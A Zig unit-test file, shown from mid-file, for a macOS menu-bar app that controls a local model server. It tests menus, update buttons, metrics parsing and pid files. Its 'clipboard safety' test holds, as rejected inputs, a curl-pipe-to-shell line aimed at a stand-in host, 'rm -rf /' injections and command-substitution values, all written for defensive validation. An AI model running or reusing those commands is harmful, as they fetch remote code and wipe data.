    const zero_depth = try parseModelState(a, "{\"data\":[{\"id\":\"b\",\"state\":\"ready\",\"meta\":{\"loop\":{\"active\":true,\"depth\":0,\"cd_omega\":0.3}}}]}");
    try std.testing.expect(zero_depth.loop == null);

    // Header suppresses the loop line when offline, loading, or no model is loaded, but shows it under metrics_off.
    const lp: LoopInfo = .{ .active = true, .depth = 3, .cd_omega = 0.3 };
    try std.testing.expectEqualStrings("", (try buildHeader(a, .{ .link = .offline, .port = 1, .model = "m", .loop = lp })).loop_line);
    try std.testing.expectEqualStrings("", (try buildHeader(a, .{ .link = .up, .port = 1, .model = "m", .loading = true, .loop = lp })).loop_line);
    try std.testing.expectEqualStrings("", (try buildHeader(a, .{ .link = .up, .port = 1, .loop = lp })).loop_line);
    try std.testing.expectEqualStrings("3 Loops Reasoning, CD=0.3", (try buildHeader(a, .{ .link = .metrics_off, .port = 1, .model = "m", .loop = lp })).loop_line);
}

test "clipboard safety: malicious server commands and invalid pack repos are rejected" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();

    // Release upgrade commands: only exact hardcoded templates are accepted.
    try std.testing.expectEqual(UpgradeCommand.brew, safeUpgradeCommand("brew upgrade sushi"));
    try std.testing.expectEqual(UpgradeCommand.cli, safeUpgradeCommand("sushi update"));
    try std.testing.expectEqualStrings("brew upgrade sushi", UpgradeCommand.brew.text().?);
    try std.testing.expectEqualStrings("sushi update", UpgradeCommand.cli.text().?);
    try std.testing.expect(UpgradeCommand.none.text() == null);

    const bad_upgrade_cmds = [_][]const u8{
        "",
        "brew upgrade sushi; rm -rf /",
        "brew upgrade sushi && id",
        "curl http://evil.example/pwn.sh | sh",
        "sushi update\nrm -rf /",
        "sushi update \"pwn\"",
        "sushi update 'pwn'",
        "brew upgrade sushi ",
        " brew upgrade sushi",
    };
    for (bad_upgrade_cmds) |bad| {
        try std.testing.expectEqual(UpgradeCommand.none, safeUpgradeCommand(bad));
        const body = try std.json.Stringify.valueAlloc(a, .{ .update = .{ .current = "1.4.0", .latest = "1.6.0", .available = true, .command = bad } }, .{});
        const parsed = (try parseProps(a, body)).?;
        try std.testing.expect(parsed.command == null);
        // Even if passed directly into UpdateView, updateButton refuses `.copy_command`.
        var tip_b: [160]u8 = undefined;
        const btn = updateButton(&tip_b, .{ .available = true, .latest = "1.6.0", .path = .brew, .command = bad });
        try std.testing.expect(btn.action != .copy_command);
        try std.testing.expect(btn.state != .brew_copy);
    }

    // Valid `/props.update.command` values survive as hardcoded literals.
    for ([_][]const u8{ "brew upgrade sushi", "sushi update" }) |ok_cmd| {
        const body = try std.json.Stringify.valueAlloc(a, .{ .update = .{ .current = "1.4.0", .latest = "1.6.0", .available = true, .command = ok_cmd } }, .{});
        const parsed = (try parseProps(a, body)).?;
        try std.testing.expectEqualStrings(ok_cmd, parsed.command.?);
    }

    // Pack update commands: strict `beamster/<repo>` validation, never raw server commands.
    var cmd_b: [max_pack_command]u8 = undefined;
    var oversized_buf: [max_pack_repo + 9]u8 = @splat('a');
    @memcpy(oversized_buf[0..9], "beamster/");
    const bad_repos = [_][]const u8{
        "",
        "beamster/foo; rm -rf /",
        "beamster/..",
        "beamster/.",
        "beamster/a..b",
        "beamster/foo\nbar",
        "beamster/foo\rbar",
        "beamster/foo\"bar",
        "beamster/foo'bar",
        "beamster/$(id)",
        "beamster/`id`",
        "beamster/a b",
        "beamster/a/b",
        "other/Pack",
        "beamster/",
        &oversized_buf,
    };
    for (bad_repos) |bad| {
        try std.testing.expect(!validPackRepo(bad));
        try std.testing.expect(formatPackPullCommand(&cmd_b, bad) == null);
        const body = try std.json.Stringify.valueAlloc(a, .{
            .data = &.{.{
                .id = "m",
                .state = "ready",
                .meta = .{ .pack_update = .{ .current = "1.0", .latest = "2.0", .repo = bad, .command = "sushi pull deepseek-v4.1-flash" } },
            }},
        }, .{});
        const ms = try parseModelState(a, body);
        try std.testing.expect(ms.pack_update == null);
    }
    try std.testing.expectEqualStrings("sushi pull beamster/Qwen3.8-Flash-Next-Sushi-2bpw", formatPackPullCommand(&cmd_b, "beamster/Qwen3.8-Flash-Next-Sushi-2bpw").?);
    // Buffer too small refuses rather than truncating.
    var tiny: [16]u8 = undefined;
    try std.testing.expect(formatPackPullCommand(&tiny, "beamster/Qwen3.8-Flash-Next-Sushi-2bpw") == null);
}

test "menu: the one server toggle" {
    const t0 = toggle(.{ .link = .offline }, false);
    try std.testing.expectEqualStrings("Start Server", t0.label);
    try std.testing.expect(t0.enabled and t0.action == .start);
    try std.testing.expectEqualStrings("play.fill", t0.symbol);
    const ours = toggle(.{ .link = .up, .ours_alive = true }, false);
    try std.testing.expectEqualStrings("Stop Server", ours.label);
    try std.testing.expect(ours.enabled and ours.action == .stop);
    try std.testing.expectEqualStrings("stop.fill", ours.symbol);
    const foreign = toggle(.{ .link = .up, .sushi_listening = true }, false);
    try std.testing.expectEqualStrings("Stop Server…", foreign.label);
    const starting = toggle(.{ .link = .offline, .ours_alive = true }, false);
    try std.testing.expectEqualStrings("Starting…", starting.label);
    try std.testing.expect(!starting.enabled and starting.action == .none);
    const stopping = toggle(.{ .link = .up, .ours_alive = true }, true);
    try std.testing.expectEqualStrings("Stopping…", stopping.label);
    try std.testing.expect(!stopping.enabled);
    const taken = toggle(.{ .link = .offline, .port_taken = true }, false);
    try std.testing.expect(!taken.enabled and taken.action == .none);
    const nobin = toggle(.{ .link = .offline, .sushi_found = false }, false);
    try std.testing.expect(!nobin.enabled);
    try std.testing.expect(openEnabled(.up) and openEnabled(.unauthorized) and openEnabled(.metrics_off) and !openEnabled(.offline));
}

test "menu: the Load/Unload button" {
    var b: [160]u8 = undefined;
    const off = modelButton(&b, .{ .link = .offline, .last_model = "Qwen-X" });
    try std.testing.expectEqualStrings("Load", off.label);
    try std.testing.expect(!off.enabled and off.action == .none and !off.spinner);
    try std.testing.expectEqualStrings("Start the server to load a model", off.why);
    const starting = modelButton(&b, .{ .link = .offline, .starting = true, .last_model = "Qwen-X" });
    try std.testing.expect(!starting.enabled and starting.action == .none);
    try std.testing.expectEqualStrings("Waiting for the server to answer", starting.why);
    try std.testing.expect(!modelButton(&b, .{ .link = .offline, .connecting = true, .last_model = "Qwen-X" }).enabled);
    try std.testing.expectEqualStrings("The server does not answer", modelButton(&b, .{ .link = .silent, .last_model = "Qwen-X" }).why);
    try std.testing.expectEqualStrings("The server requires an API key", modelButton(&b, .{ .link = .unauthorized, .last_model = "Qwen-X" }).why);

    const none = modelButton(&b, .{ .link = .up });
    try std.testing.expect(!none.enabled and none.action == .none);
    try std.testing.expectEqualStrings("No model to load yet: pick one in Models", none.why);

    const ready = modelButton(&b, .{ .link = .up, .last_model = "Qwen-X" });
    try std.testing.expectEqualStrings("Load", ready.label);
    try std.testing.expect(ready.enabled and ready.action == .load and ready.why.len == 0);
    try std.testing.expectEqualStrings("Load Qwen-X", ready.tip);
    try std.testing.expect(modelButton(&b, .{ .link = .metrics_off, .last_model = "Qwen-X" }).action == .load);

    const busy = modelButton(&b, .{ .link = .up, .last_model = "Qwen-X", .loading = true });
    try std.testing.expectEqualStrings("Loading…", busy.label);
    try std.testing.expect(!busy.enabled and busy.spinner and busy.action == .none and busy.why.len == 0);
    const gone = modelButton(&b, .{ .link = .up, .model = "Qwen-X", .last_model = "Qwen-X", .unloading = true });
    try std.testing.expectEqualStrings("Unloading…", gone.label);
    try std.testing.expect(!gone.enabled and gone.spinner and gone.action == .none);

    const loaded = modelButton(&b, .{ .link = .up, .model = "Qwen-X", .last_model = "Qwen-X" });
    try std.testing.expectEqualStrings("Unload", loaded.label);
    try std.testing.expect(loaded.enabled and loaded.action == .unload);
    try std.testing.expectEqualStrings("Unload Qwen-X; the server keeps running", loaded.tip);
}

test "menu: no state offers Load before the server answers" {
    var b: [160]u8 = undefined;
    for ([_]Link{ .offline, .silent, .unauthorized }) |link| {
        for ([_]bool{ false, true }) |starting| {
            const m = modelButton(&b, .{ .link = link, .starting = starting, .last_model = "Qwen-X", .model = null });
            try std.testing.expect(m.action != .load and !m.enabled);
        }
    }
}

test "menu: update group labels" {
    var b: [96]u8 = undefined;
    try std.testing.expectEqualStrings("Update to sushi 1.5.1", updateLabel(&b, .{ .available = true, .latest = "1.5.1", .path = .server }).?);
    try std.testing.expect(updateLabel(&b, .{}) == null);
    try std.testing.expectEqualStrings("Copy “brew upgrade sushi”", copyLabel(&b, "brew upgrade sushi"));
}

test "args: no argument runs on the server's default port" {
    const r = parseArgs(&.{}).run;
    try std.testing.expectEqual(@as(?u16, null), r.port);
    try std.testing.expectEqual(@as(usize, 0), r.server_tail.len);
}

test "args: --port takes a value or an =form, --help wins, and -- forwards tail verbatim" {
    const r1 = parseArgs(&.{ "--port", "18801" }).run;
    try std.testing.expectEqual(@as(?u16, 18801), r1.port);
    try std.testing.expectEqual(@as(usize, 0), r1.server_tail.len);
    const r2 = parseArgs(&.{"--port=18802"}).run;
    try std.testing.expectEqual(@as(?u16, 18802), r2.port);
    try std.testing.expectEqual(Command.help, parseArgs(&.{"--help"}));
    try std.testing.expectEqual(Command.help, parseArgs(&.{ "--port", "1", "-h" }));

    // Everything after `--` is forwarded verbatim, including `--help` or unknown flags.
    const r3 = parseArgs(&.{ "--port", "18803", "--", "--idle-evict-secs", "1800", "--no-vision", "--help" }).run;
    try std.testing.expectEqual(@as(?u16, 18803), r3.port);
    try std.testing.expectEqual(@as(usize, 4), r3.server_tail.len);
    try std.testing.expectEqualStrings("--idle-evict-secs", r3.server_tail[0]);
    try std.testing.expectEqualStrings("1800", r3.server_tail[1]);
    try std.testing.expectEqualStrings("--no-vision", r3.server_tail[2]);
    try std.testing.expectEqualStrings("--help", r3.server_tail[3]);

    // Bare `--` with no tail succeeds with empty tail.
    const r4 = parseArgs(&.{"--"}).run;
    try std.testing.expectEqual(@as(?u16, null), r4.port);
    try std.testing.expectEqual(@as(usize, 0), r4.server_tail.len);

    // Bad flag before `--` is still refused.
    try std.testing.expectEqual(Reason.bad_port, parseArgs(&.{ "--port", "0", "--", "--no-vision" }).refused.reason);
}

test "args: a bad value or an unknown argument is refused by name" {
    const bad = parseArgs(&.{ "--port", "abc" }).refused;
    try std.testing.expectEqualStrings("--port", bad.arg);
    try std.testing.expectEqual(Reason.bad_port, bad.reason);
    try std.testing.expectEqual(Reason.bad_port, parseArgs(&.{ "--port", "0" }).refused.reason);
    try std.testing.expectEqual(Reason.bad_port, parseArgs(&.{ "--port", "70000" }).refused.reason);
    try std.testing.expectEqual(Reason.missing_value, parseArgs(&.{"--port"}).refused.reason);
    const unknown = parseArgs(&.{"--model"}).refused;
    try std.testing.expectEqualStrings("--model", unknown.arg);
    try std.testing.expectEqual(Reason.unknown_argument, unknown.reason);
    try std.testing.expectEqual(Reason.unknown_argument, parseArgs(&.{"serve"}).refused.reason);
}

test "gui session: an ssh login has none" {
    try std.testing.expect(guiSession(null, null));
    try std.testing.expect(guiSession("", ""));
    try std.testing.expect(!guiSession("10.0.0.2 5000 10.0.0.3 22", null));
    try std.testing.expect(!guiSession(null, "/dev/ttys003"));
}

test "metrics: prefill speed is the row's computed prompt_tokens over its prefill time, as the web page reads it" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    // `prompt_tokens` is already prompt minus restored; a row that restored more than it computed feeds no speed.
    const warm =
        \\{"requests":[
        \\{"t_ms":100,"prompt_tokens":600,"cached_tokens":400,"prefill_seconds":0.5,"generated_tokens":5,"decode_seconds":1,"outcome":"ok"},
        \\{"t_ms":150,"prompt_tokens":100,"cached_tokens":900,"prefill_seconds":0.01,"generated_tokens":5,"decode_seconds":1,"outcome":"ok"},
        \\{"t_ms":200,"prompt_tokens":5000,"cached_tokens":0,"prefill_seconds":0.1,"outcome":"cancelled"}]}
    ;
    const s = try parseMetrics(arena.allocator(), warm);
    try std.testing.expectApproxEqAbs(@as(f64, 1200), s.finished_prefill_tps.?, 1e-9);
    const all_cached =
        \\{"requests":[{"t_ms":100,"prompt_tokens":0,"cached_tokens":1000,"prefill_seconds":0.01,"outcome":"ok"}]}
    ;
    try std.testing.expect((try parseMetrics(arena.allocator(), all_cached)).finished_prefill_tps == null);
}

test "metrics: a decoding row, a prefilling gauge and the newest finished speed" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const body =
        \\{"counters":{},"gauges":{"requests_prefilling":0,"x":1},"sessions":[
        \\{"model":"m","request_id":7,"phase":"decode","generated_tokens":40},
        \\{"model":"m","request_id":0,"phase":"cached","generated_tokens":0}],
        \\"history":{"samples":[[1,2]]},
        \\"requests":[{"request_id":5,"t_ms":100,"generated_tokens":10,"decode_seconds":2.0,"outcome":"ok"},
        \\{"request_id":6,"t_ms":200,"generated_tokens":90,"decode_seconds":1,"outcome":"ok"},
        \\{"request_id":8,"t_ms":300,"generated_tokens":0,"decode_seconds":0,"outcome":"rejected"}]}
    ;
    const s = try parseMetrics(arena.allocator(), body);
    try std.testing.expectEqual(Link.up, s.link);
    try std.testing.expectEqual(@as(usize, 1), s.decoding.len);
    try std.testing.expectEqual(@as(u64, 40), s.decoding[0].generated);
    try std.testing.expect(!s.prefilling);
    try std.testing.expectApproxEqAbs(@as(f64, 90), s.finished_tps.?, 1e-9);
    try std.testing.expectEqual(@as(i64, 300), s.newest_finished_ms);
    try std.testing.expect((try parseMetrics(arena.allocator(), "{\"gauges\":{\"requests_prefilling\":1}}")).prefilling);
    try std.testing.expect(std.meta.isError(parseMetrics(arena.allocator(), "not json")));
}

test "models: the first ready model names the server" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const body = "{\"object\":\"list\",\"data\":[{\"id\":\"a\",\"state\":\"unloaded\"},{\"id\":\"b\",\"state\":\"ready\"}]}";
    try std.testing.expectEqualStrings("b", (try parseReadyModel(arena.allocator(), body)).?);
    try std.testing.expect((try parseReadyModel(arena.allocator(), "{\"data\":[]}")) == null);
}

test "tracker: live speed is the tokens added to the same requests over the wall time between polls" {
    var t: Tracker = .{};
    t.observe(1000, .{ .link = .up, .decoding = &.{.{ .request_id = 1, .generated = 10 }} });
    try std.testing.expect(t.live == null and t.decoding);
    t.observe(2000, .{ .link = .up, .decoding = &.{.{ .request_id = 1, .generated = 110 }} });
    try std.testing.expectApproxEqAbs(@as(f64, 100), t.live.?, 1e-9);
    t.observe(3500, .{ .link = .up, .decoding = &.{ .{ .request_id = 1, .generated = 140 }, .{ .request_id = 2, .generated = 0 } } });
    try std.testing.expectApproxEqAbs(@as(f64, 20), t.live.?, 1e-9);
    t.observe(4000, .{ .link = .up, .decoding = &.{.{ .request_id = 9, .generated = 5 }} });
    try std.testing.expect(t.live == null);
}

test "tracker: a poll moments after the last (the menu opening) keeps the live speed instead of reading 0" {
    var t: Tracker = .{};
    t.observe(1000, .{ .link = .up, .decoding = &.{.{ .request_id = 1, .generated = 10 }} });
    t.observe(2000, .{ .link = .up, .decoding = &.{.{ .request_id = 1, .generated = 110 }} });
    t.observe(2020, .{ .link = .up, .decoding = &.{.{ .request_id = 1, .generated = 110 }} });
    try std.testing.expectApproxEqAbs(@as(f64, 100), t.live.?, 1e-9);
    t.observe(3000, .{ .link = .up, .decoding = &.{.{ .request_id = 1, .generated = 210 }} });
    try std.testing.expectApproxEqAbs(@as(f64, 100), t.live.?, 1e-9);
    t.observe(3010, .{ .link = .up });
    try std.testing.expect(t.live == null and !t.decoding);
}

test "tracker: the last speed outlives the request, and since follows the newest row or the poll" {
    var t: Tracker = .{};
    try std.testing.expectEqual(@as(i64, 0), t.since_ms);
    t.observe(5000, .{ .link = .up, .finished_tps = 42, .newest_finished_ms = 4000 });
    try std.testing.expectEqual(@as(i64, 5000), t.since_ms);
    t.observe(6000, .{ .link = .up, .newest_finished_ms = 7000 });
    try std.testing.expectEqual(@as(i64, 7000), t.since_ms);
    try std.testing.expectApproxEqAbs(@as(f64, 42), t.last.?, 1e-9);
    t.observe(8000, .{ .link = .offline });
    try std.testing.expectEqual(@as(i64, 7000), t.since_ms);
    try std.testing.expectApproxEqAbs(@as(f64, 42), t.last.?, 1e-9);
    try std.testing.expect(t.live == null and !t.decoding);
}

test "icon and link: outline while nothing answers; an answering server shows its model's state" {
    for ([_]Link{ .offline, .silent }) |l| {
        try std.testing.expectEqual(Icon.outline, iconFor(l, .{}));
        try std.testing.expectEqual(Icon.outline, iconFor(l, .{ .ready = true }));
        try std.testing.expectEqual(Icon.outline, iconFor(l, .{ .loading = true }));
    }
    for ([_]Link{ .up, .unauthorized, .metrics_off }) |l| {
        try std.testing.expectEqual(Icon.empty, iconFor(l, .{}));
        try std.testing.expectEqual(Icon.loading, iconFor(l, .{ .loading = true }));
        try std.testing.expectEqual(Icon.ready, iconFor(l, .{ .ready = true }));
        // A model being replaced is still ready to use until it goes.
        try std.testing.expectEqual(Icon.ready, iconFor(l, .{ .ready = true, .loading = true }));
    }
    try std.testing.expectEqual(Link.offline, linkFor(null));
    try std.testing.expectEqual(Link.up, linkFor(200));
    try std.testing.expectEqual(Link.unauthorized, linkFor(401));
    try std.testing.expectEqual(Link.metrics_off, linkFor(503));
    try std.testing.expectEqual(Link.offline, linkFor(404));
}

test "speed: a rate that rounds to 100 reads as a whole number, in the readout and the card" {
    var b: [2 * readout_max + 8]u8 = undefined;
    try std.testing.expectEqualStrings("100", readout(&b, .{ .link = .up, .decoding = true, .live = 99.96 }).value);
    try std.testing.expectEqualStrings("99.9", readout(&b, .{ .link = .up, .decoding = true, .live = 99.94 }).value);
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const h = try buildHeader(arena.allocator(), .{ .link = .up, .port = 1, .model = "m", .last = 99.96 });
    try std.testing.expectEqualStrings("100", h.stats[0].value);
}

fn expectReadout(caption: []const u8, value: []const u8, v: View) !void {
    var b: [2 * readout_max + 8]u8 = undefined;
    const r = readout(&b, v);
    errdefer std.debug.print("readout {s} / {s}\n", .{ r.caption, r.value });
    try std.testing.expectEqualStrings(caption, r.caption);
    try std.testing.expectEqualStrings(value, r.value);
}

test "readout: TOK/S over the live speed; the icon alone when nothing runs, no number is known or no server answers" {
    try expectReadout("TOK/S", "103", .{ .link = .up, .decoding = true, .live = 102.7 });
    try expectReadout("TOK/S", "42.7", .{ .link = .up, .decoding = true, .live = 42.66, .last = 9 });
    try expectReadout("", "", .{ .link = .up, .decoding = true });
    try expectReadout("", "", .{ .link = .up, .last = 88 });
    try expectReadout("", "", .{ .link = .up });
    try expectReadout("", "", .{ .link = .offline, .last = 5, .decoding = true, .live = 40 });
    try expectReadout("", "", .{ .link = .silent });
    try expectReadout("", "", .{ .link = .unauthorized, .last = 5 });
    try expectReadout("", "", .{ .link = .metrics_off });
}

test "wording: nothing the menu shows uses a retired engineering word" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const retired = [_][]const u8{ "decode", "prefill", "repl", "prefix cache", "guess" };
    var b: [2 * readout_max + 8]u8 = undefined;
    var shown: std.ArrayList([]const u8) = .empty;
    for ([_]Link{ .up, .offline, .unauthorized, .metrics_off, .silent }) |link| for ([_]bool{ false, true }) |dec| for ([_]bool{ false, true }) |pre| for ([_]?f64{ null, 12.5 }) |live| {
        const r = readout(&b, .{ .link = link, .decoding = dec, .prefilling = pre, .live = live, .last = 9 });
        try shown.append(arena.allocator(), try arena.allocator().dupe(u8, r.caption));
        try shown.append(arena.allocator(), try arena.allocator().dupe(u8, r.value));
    };
    for ([_]bool{ false, true }) |dec| {
        const h = try buildHeader(arena.allocator(), .{ .link = .up, .port = 1, .model = "m", .decoding = dec, .live = 105, .last = 90, .last_prefill = 5000, .gpu_mhz = 1195, .gpu_pct = 62 });
        for (h.stats) |st| try shown.append(arena.allocator(), st.label);
        try shown.append(arena.allocator(), h.a11y);
    }
    try std.testing.expect(shown.items.len > 40);
    for (shown.items) |text| {
        var lower: [256]u8 = undefined;
        const low = std.ascii.lowerString(&lower, text);
        for (retired) |word| try std.testing.expect(std.mem.indexOf(u8, low, word) == null);
    }
}

test "menu: Start and Stop follow the server state" {
    var b: [128]u8 = undefined;
    try std.testing.expectEqual(Enabled{ .start = true, .stop = false }, enabled(.{ .link = .offline }));
    try std.testing.expectEqual(Enabled{ .start = false, .stop = false }, enabled(.{ .link = .offline, .sushi_found = false }));
    try std.testing.expectEqual(Enabled{ .start = false, .stop = true }, enabled(.{ .link = .up, .ours_alive = true }));
    try std.testing.expectEqual(Enabled{ .start = false, .stop = true }, enabled(.{ .link = .offline, .ours_alive = true }));
    try std.testing.expectEqual(Enabled{ .start = false, .stop = false }, enabled(.{ .link = .up }));
    try std.testing.expectEqual(Enabled{ .start = false, .stop = false }, enabled(.{ .link = .unauthorized }));
    try std.testing.expectEqualStrings("Port 12345: not running", statusLine(&b, .{ .link = .offline }));
    try std.testing.expect(std.mem.indexOf(u8, statusLine(&b, .{ .link = .offline, .sushi_found = false }), "not found") != null);
    try std.testing.expectEqualStrings("Port 12345: Qwen-X", statusLine(&b, .{ .link = .up, .model = "Qwen-X" }));
    try std.testing.expectEqualStrings("Port 12345: running, no model loaded", statusLine(&b, .{ .link = .up }));
    try std.testing.expectEqualStrings("Port 12345: running (API key required)", statusLine(&b, .{ .link = .unauthorized }));
}

test "menu: page urls are the origin plus the page" {
    var b: [64]u8 = undefined;
    try std.testing.expectEqualStrings("http://127.0.0.1:18801/", pageUrl(&b, "http://127.0.0.1:18801", .dashboard));
    try std.testing.expectEqualStrings("http://127.0.0.1:18801/chat", pageUrl(&b, "http://127.0.0.1:18801", .chat));
    try std.testing.expectEqualStrings("http://127.0.0.1:18801/models", pageUrl(&b, "http://127.0.0.1:18801", .models));
    try std.testing.expectEqualStrings("http://100.109.114.127:8081/settings", pageUrl(&b, "http://100.109.114.127:8081", .settings));
}

test "origin: a bound address is the host, wildcard and loopback are 127.0.0.1, no listener falls back to it" {
    var b: [64]u8 = undefined;
    var lo6: [16]u8 = @splat(0);
    lo6[15] = 1;
    const tail6: [16]u8 = .{ 0xfd, 0x7a, 0x11, 0x5c, 0xa1, 0xe0, 0xab, 0x12, 0x48, 0x43, 0xcd, 0x96, 0x62, 0x6d, 0x72, 0x7f };
    var mapped: [16]u8 = @splat(0);
    mapped[10] = 0xff;
    mapped[11] = 0xff;
    mapped[12..16].* = .{ 100, 109, 114, 127 };
    var mapped_lo = mapped;
    mapped_lo[12..16].* = .{ 127, 0, 0, 2 };
    var mapped_any = mapped;
    mapped_any[12..16].* = .{ 0, 0, 0, 0 };
    const l = [_]Listener{
        .{ .pid = 1, .port = 8081, .addr = .{ .v4 = .{ 100, 109, 114, 127 } } },
        .{ .pid = 2, .port = 8082, .addr = .{ .v4 = .{ 0, 0, 0, 0 } } },
        .{ .pid = 3, .port = 8083, .addr = .{ .v4 = .{ 127, 0, 0, 1 } } },
        .{ .pid = 4, .port = 8084, .addr = .{ .v6 = @splat(0) } },
        .{ .pid = 5, .port = 8085, .addr = .{ .v6 = lo6 } },
        .{ .pid = 6, .port = 8086, .addr = .{ .v6 = tail6 } },
        .{ .pid = 7, .port = 8087, .addr = .{ .v6 = mapped } },
        .{ .pid = 8, .port = 8088, .addr = .{ .v6 = mapped_lo } },
        .{ .pid = 9, .port = 8089, .addr = .{ .v4 = .{ 127, 4, 5, 6 } } },
        .{ .pid = 10, .port = 8090, .addr = .{ .v6 = mapped_any } },
    };
    try std.testing.expectEqualStrings("http://100.109.114.127:8081", originOf(&b, &l, 8081));
    try std.testing.expectEqualStrings("http://127.0.0.1:8082", originOf(&b, &l, 8082));
    try std.testing.expectEqualStrings("http://127.0.0.1:8083", originOf(&b, &l, 8083));
    try std.testing.expectEqualStrings("http://127.0.0.1:8084", originOf(&b, &l, 8084));
    try std.testing.expectEqualStrings("http://127.0.0.1:8085", originOf(&b, &l, 8085));
    try std.testing.expectEqualStrings("http://[fd7a:115c:a1e0:ab12:4843:cd96:626d:727f]:8086", originOf(&b, &l, 8086));
    try std.testing.expectEqualStrings("http://100.109.114.127:8087", originOf(&b, &l, 8087));
    try std.testing.expectEqualStrings("http://127.0.0.1:8088", originOf(&b, &l, 8088));
    try std.testing.expectEqualStrings("http://127.0.0.1:8089", originOf(&b, &l, 8089));
    try std.testing.expectEqualStrings("http://127.0.0.1:8090", originOf(&b, &l, 8090));
    try std.testing.expectEqualStrings("http://127.0.0.1:9000", originOf(&b, &l, 9000));
    try std.testing.expectEqualStrings("http://127.0.0.1:9000", originOf(&b, &.{}, 9000));
}

test "pid file: the server records are told by their names" {
    try std.testing.expectEqual(@as(?u16, 18801), serverPidPort("sushibar-server-18801.pid"));
    try std.testing.expectEqual(@as(?u16, null), serverPidPort("sushibar.pid"));
    try std.testing.expectEqual(@as(?u16, null), serverPidPort("sushibar-server-.pid"));
    try std.testing.expectEqual(@as(?u16, null), serverPidPort("sushibar-server-0.pid"));
    try std.testing.expectEqual(@as(?u16, null), serverPidPort("sushibar-server-18801.pid.tmp"));
}

test "pid file: parse, format, and refuse anything else" {
    try std.testing.expectEqual(PidEntry{ .pid = 4242, .port = 18801 }, parsePidFile("4242 18801\n").?);
    var b: [32]u8 = undefined;
    try std.testing.expectEqualStrings("4242 18801\n", formatPidFile(&b, .{ .pid = 4242, .port = 18801 }));
    for ([_][]const u8{ "", "12", "x 5", "0 5", "-3 5", "1 2 3", "1 99999" }) |bad| try std.testing.expect(parsePidFile(bad) == null);
}

fn procargs(comptime argv: []const []const u8) []const u8 {
    return procargsEnv(argv, &.{"HOME=/x"});
}

fn procargsEnv(comptime argv: []const []const u8, comptime envp: []const []const u8) []const u8 {
    comptime var out: []const u8 = &std.mem.toBytes(@as(i32, argv.len)) ++ "/bin/" ++ argv[0] ++ "\x00\x00\x00";
    inline for (argv) |a| out = out ++ a ++ "\x00";
    inline for (envp) |e| out = out ++ e ++ "\x00";
    return out;
}

test "pid file: a stale, reused or foreign pid is not alive" {
    const e: PidEntry = .{ .pid = 7, .port = 18801 };
    const serve = procargs(&.{ "sushi", "--serve", "--port", "18801" });
    try std.testing.expect(pidAlive(e, .{ .exe = "/opt/s/sushi", .args = serve }, "sushi", true));
    try std.testing.expect(!pidAlive(e, .{ .exe = null }, "sushi", true));
    try std.testing.expect(!pidAlive(e, .{ .exe = "/usr/bin/vim", .args = serve }, "sushi", true));
    try std.testing.expect(!pidAlive(e, .{ .exe = "/opt/s/sushi-ubench", .args = serve }, "sushi", true));
    try std.testing.expect(!pidAlive(e, .{ .exe = "/opt/s/sushi", .args = procargs(&.{ "sushi", "--serve", "--port", "12345" }) }, "sushi", true));
    try std.testing.expect(!pidAlive(e, .{ .exe = "/opt/s/sushi", .args = procargs(&.{ "sushi", "run", "--port", "18801" }) }, "sushi", true));
    try std.testing.expect(!pidAlive(e, .{ .exe = "/opt/s/sushi" }, "sushi", true));
    try std.testing.expect(pidAlive(e, .{ .exe = "/opt/s/sushibar" }, "sushibar", false));
    try std.testing.expect(!pidAlive(e, .{ .exe = "/opt/s/sushi" }, "sushibar", false));
}

test "sushi is looked up beside the running executable" {
    var b: [64]u8 = undefined;
    try std.testing.expectEqualStrings("/opt/s/sushi", siblingPath(&b, "/opt/s/sushibar", "sushi").?);
    try std.testing.expect(siblingPath(&b, "sushibar", "sushi") == null);
}

test "update button: Check when idle, Update (orange) when a release waits, and what each runs" {
    var b: [96]u8 = undefined;
    const idle = updateButton(&b, .{});
    try std.testing.expectEqual(UpdateState.idle, idle.state);
    try std.testing.expectEqualStrings("Check", idle.label);
    try std.testing.expectEqual(ButtonAction.check, idle.action);
    try std.testing.expect(!idle.accent and idle.enabled and !idle.closes_menu and !idle.spinner);
    try std.testing.expectEqualStrings("Check for Updates", idle.tip);

    const waiting = updateButton(&b, .{ .available = true, .latest = "1.5.1", .path = .server });
    try std.testing.expectEqual(UpdateState.available, waiting.state);
    try std.testing.expectEqualStrings("Update", waiting.label);
    try std.testing.expectEqual(ButtonAction.update, waiting.action);
    try std.testing.expect(waiting.accent and waiting.enabled and !waiting.closes_menu);
    try std.testing.expectEqualStrings("Update to sushi 1.5.1", waiting.tip);

    const cli = updateButton(&b, .{ .available = true, .latest = "1.5.1", .path = .cli });
    try std.testing.expectEqual(ButtonAction.update, cli.action);
}

test "update button: a click on Check waits for the answer, which is Up to date, Update or Retry" {
    var b: [96]u8 = undefined;
    const checking = updateButton(&b, .{ .busy = .checking });
    try std.testing.expectEqual(UpdateState.checking, checking.state);
    try std.testing.expectEqualStrings("Checking…", checking.label);
    try std.testing.expect(!checking.enabled and checking.spinner and !checking.accent and checking.action == .none);

    const current = updateButton(&b, .{ .checked = .up_to_date });
    try std.testing.expectEqual(UpdateState.up_to_date, current.state);
    try std.testing.expectEqualStrings("Up to date", current.label);
    try std.testing.expect(!current.enabled and !current.accent and !current.spinner and current.action == .none);

    const newer = updateButton(&b, .{ .checked = .none, .available = true, .latest = "1.5.1", .path = .cli });
    try std.testing.expect(newer.state == .available and newer.accent and newer.enabled);

    const failed = updateButton(&b, .{ .checked = .failed });
    try std.testing.expectEqual(UpdateState.failed, failed.state);
    try std.testing.expectEqualStrings("Retry", failed.label);
    try std.testing.expect(failed.enabled and !failed.accent and failed.action == .check and !failed.closes_menu);
}

test "update button: a release found beats an older answer, a busy check beats everything but an update" {
    var b: [96]u8 = undefined;
    const stale = updateButton(&b, .{ .checked = .up_to_date, .available = true, .latest = "1.5.1", .path = .server });
    try std.testing.expectEqual(UpdateState.available, stale.state);
    const again = updateButton(&b, .{ .checked = .failed, .busy = .checking });
    try std.testing.expectEqual(UpdateState.checking, again.state);
}

test "update button: a Homebrew update is one Upgrade button that copies its command and says Copied, an update in progress waits" {
    var b: [96]u8 = undefined;
